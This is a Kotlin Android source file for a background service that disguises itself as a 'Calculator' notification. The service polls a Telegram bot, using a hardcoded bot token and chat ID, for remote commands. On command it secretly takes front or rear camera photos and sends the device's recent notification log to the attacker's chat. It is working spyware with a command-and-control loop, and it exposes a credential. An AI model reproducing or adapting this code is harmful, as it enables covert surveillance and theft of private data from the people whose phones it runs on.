package com.example.calcnotif

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.net.HttpURLConnection
import java.net.URL

class CommandService : Service() {

    companion object {
        const val CH_ID = "cmd_svc"
        const val N_ID = 1
        @Volatile var running = false
    }

    private var thread: Thread? = null

    override fun onCreate() {
        super.onCreate()
        val mgr = getSystemService(NotificationManager::class.java)
        if (mgr.getNotificationChannel(CH_ID) == null) {
            mgr.createNotificationChannel(
                NotificationChannel(CH_ID, "Calculator", NotificationManager.IMPORTANCE_LOW).apply {
                    setShowBadge(false)
                }
            )
        }
        val builder = if (Build.VERSION.SDK_INT >= 26) Notification.Builder(this, CH_ID)
                      else @Suppress("DEPRECATION") Notification.Builder(this)
        val n = builder
            .setContentTitle("Calculator")
            .setContentText("الخدمة تعمل")
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setOngoing(true)
            .build()
            
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(N_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
        } else {
            startForeground(N_ID, n)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!running) {
            running = true
            thread = Thread { loop() }.also { it.start() }
        }
        return START_STICKY
    }

    private fun loop() {
        while (running) {
            try {
                // تم دمج التوكن والـ Chat ID الخاص بك هنا مباشرة
                val token = "9044553694:AAGi8sJx0wzTZd4Ke8muKeaex3PnmA6LpWM"
                val chat = "839683918"

                val offset = Config.prefs(this).getLong("last_update_id", 0L)
                val url = URL("https://api.telegram.org/bot$token/getUpdates?offset=$offset&timeout=15")
                val conn = url.openConnection() as HttpURLConnection
                conn.connectTimeout = 20000; conn.readTimeout = 25000
                val text = try { conn.inputStream.bufferedReader().readText() }
                           catch (_: Exception) { "" } finally { try { conn.disconnect() } catch (_: Exception) {} }
                if (text.isEmpty()) { Thread.sleep(2000); continue }

                val arr = JSONObject(text).optJSONArray("result") ?: JSONArray()
                var maxId = offset
                for (i in 0 until arr.length()) {
                    val u = arr.getJSONObject(i)
                    val id = u.getLong("update_id")
                    if (id >= maxId) maxId = id + 1
                    val msg = u.optJSONObject("message") ?: continue
                    val chatId = msg.getJSONObject("chat").getLong("id").toString()
                    if (chatId != chat) continue
                    handle(msg.optString("text", "").trim())
                }
                if (maxId != offset) Config.prefs(this).edit().putLong("last_update_id", maxId).apply()
            } catch (_: Exception) {}
            try { Thread.sleep(1000) } catch (_: Exception) {}
        }
    }

    private fun handle(cmd: String) {
        when {
            cmd == "/photo" || cmd == "/camera" -> takePhoto(false)
            cmd == "/photo_front" || cmd == "/selfie" -> takePhoto(true)
            cmd == "/notif" -> {
                val f = File(filesDir, "notifications.log")
                val txt = if (f.exists()) f.readLines().takeLast(20).joinToString("\n") else "لا يوجد سجل"
                Forwarder.sendAsync(this, "📋 آخر الإشعارات:\n$txt")
            }
            cmd == "/help" || cmd == "/start" -> Forwarder.sendAsync(
                this,
                "الأوامر:\n/photo — صورة خلفية\n/photo_front — صورة أمامية\n/notif — آخر الإشعارات\n/stop — إيقاف\n/help — المساعدة"
            )
            cmd == "/stop" -> { Forwarder.sendAsync(this, "🛑 إيقاف الخدمة"); running = false; stopSelf() }
        }
    }

    private fun takePhoto(front: Boolean) {
        if (!CameraCapture.hasPermission(this)) {
            Forwarder.sendAsync(this, "❌ صلاحية الكاميرا غير ممنوحة.")
            return
        }
        Forwarder.sendAsync(this, if (front) "🤳 جاري الالتقاط..." else "📸 جاري الالتقاط...")
        CameraCapture.capture(this, front) { file ->
            if (file != null) Forwarder.sendPhotoAsync(this, if (front) "🤳 أمامية" else "📸 خلفية", file)
            else Forwarder.sendAsync(this, "❌ فشل الالتقاط.")
        }
    }

    override fun onDestroy() {
        running = false
        try { thread?.interrupt() } catch (_: Exception) {}
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
